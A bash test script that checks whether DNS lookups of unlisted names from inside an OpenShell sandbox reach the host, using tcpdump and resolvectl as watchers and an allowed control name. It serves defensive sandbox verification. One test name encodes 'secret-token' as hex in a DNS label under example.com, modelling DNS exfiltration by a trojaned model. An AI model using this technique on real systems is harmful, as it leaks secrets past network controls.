#!/usr/bin/env bash
# Does a DNS lookup of an UNLISTED name inside the sandbox leave the host?
#
# Run it yourself (it asks for sudo once): bash environments/openshell/scripts/dns_unlisted_check.sh
#
# While the sandbox looks up names nobody has ever used (a random label each run, so no
# cache can answer), two watchers record every DNS query on the host:
#   - tcpdump on every interface, port 53: plain-text DNS from any process or container,
#     including systemd-resolved forwarding to its upstream servers
#   - resolvectl monitor: every query that passes through systemd-resolved
# The control is a random name under *.googleapis.com, which the testbed preset allows, so
# OpenShell must really resolve it (checked: "Policy DNS mapped ... resolved=172.217..."). If the control shows up and the unlisted names don't,
# unlisted names don't leave the host. A 60 s wait afterwards catches lookups made in the
# background after the sandbox got its REFUSED.
# Result of 2026-12-07: they don't (openshell_gaps.md, "Closed: unlisted DNS names").
set -euo pipefail

SANDBOX=${SANDBOX:-hermes}
WAIT=${WAIT:-60}
out=$(mktemp -d -t dnscheck-XXXXXX)
rnd() { head -c8 /dev/urandom | xxd -p; }

# allowed (testbed/doh), so it must be seen. One label only: the policy's * in *.googleapis.com
# matches a single label, so dnscheck-x.storage.googleapis.com would be refused like the rest.
control="dnscheck-$(rnd).googleapis.com"
unlisted_fake="dnscheck-$(rnd).example.net"         # unlisted, domain without such names
unlisted_real="dnscheck-$(rnd).wikipedia.org"       # unlisted, under a real domain
exfil_shaped="$(printf 'secret-token' | xxd -p).dnscheck-$(rnd).example.com"  # data in the label, Model-as-a-Trojan style

preset=$(cat "$(dirname "$0")/../.lab/preset-hermes" 2>/dev/null || echo unknown)
echo "sandbox $SANDBOX, preset $preset; captures in $out"
[ "$preset" = testbed ] || [ "$preset" = doh ] || echo "warning: the control name is allowed only under testbed and doh"

sudo -v
# The captures are written by this shell, as you, so the files aren't owned by root.
# shellcheck disable=SC2024
sudo tcpdump -i any -n -l -U 'port 53' > "$out/tcpdump.txt" 2> "$out/tcpdump.err" &
tcp_pid=$!
# shellcheck disable=SC2024
sudo resolvectl monitor > "$out/resolved.txt" 2>&1 &
mon_pid=$!
cleanup() { sudo kill "$tcp_pid" "$mon_pid" 2>/dev/null || true; }
trap cleanup EXIT
sleep 3   # let both watchers start

echo "looking up from inside the sandbox:"
openshell sandbox exec -n "$SANDBOX" --no-login-shell --no-tty -- bash -c "
for n in $control $unlisted_fake $unlisted_real $exfil_shaped; do
  r=\$(dig +tries=1 +time=5 \$n A 2>&1)
  printf '  %-75s %s, %s\n' \$n \"\$(echo \"\$r\" | grep -o 'status: [A-Z]*')\" \"\$(echo \"\$r\" | grep -o 'Query time: [0-9]* msec')\"
done"

echo "waiting ${WAIT}s for any background lookups..."
sleep "$WAIT"
cleanup
sleep 1

echo
echo "result (a name counts as seen if either watcher recorded it):"
for n in "$control" "$unlisted_fake" "$unlisted_real" "$exfil_shaped"; do
  label=${n%%.*}
  t=$(grep -c -F "$label" "$out/tcpdump.txt" || true)
  m=$(grep -c -F "$label" "$out/resolved.txt" || true)
  if [ "$t" -gt 0 ] || [ "$m" -gt 0 ]; then verdict="SEEN on the host (tcpdump $t, resolved $m)"; else verdict="not seen"; fi
  printf '  %-75s %s\n' "$n" "$verdict"
done
echo
if ! grep -q -F "${control%%.*}" "$out/tcpdump.txt" "$out/resolved.txt"; then
  echo "INCONCLUSIVE: the allowed control name wasn't seen either, so the capture missed lookups."
  echo "Check $out/tcpdump.err and $out/resolved.txt."
else
  echo "The control was seen, so the capture works. Any unlisted name marked 'not seen' did not"
  echo "leave the host. Upstream lines (to 100.100.100.100, 192.168.1.1 or another server) for an"
  echo "unlisted name would mean unlisted names leak. Raw captures: $out"
fi
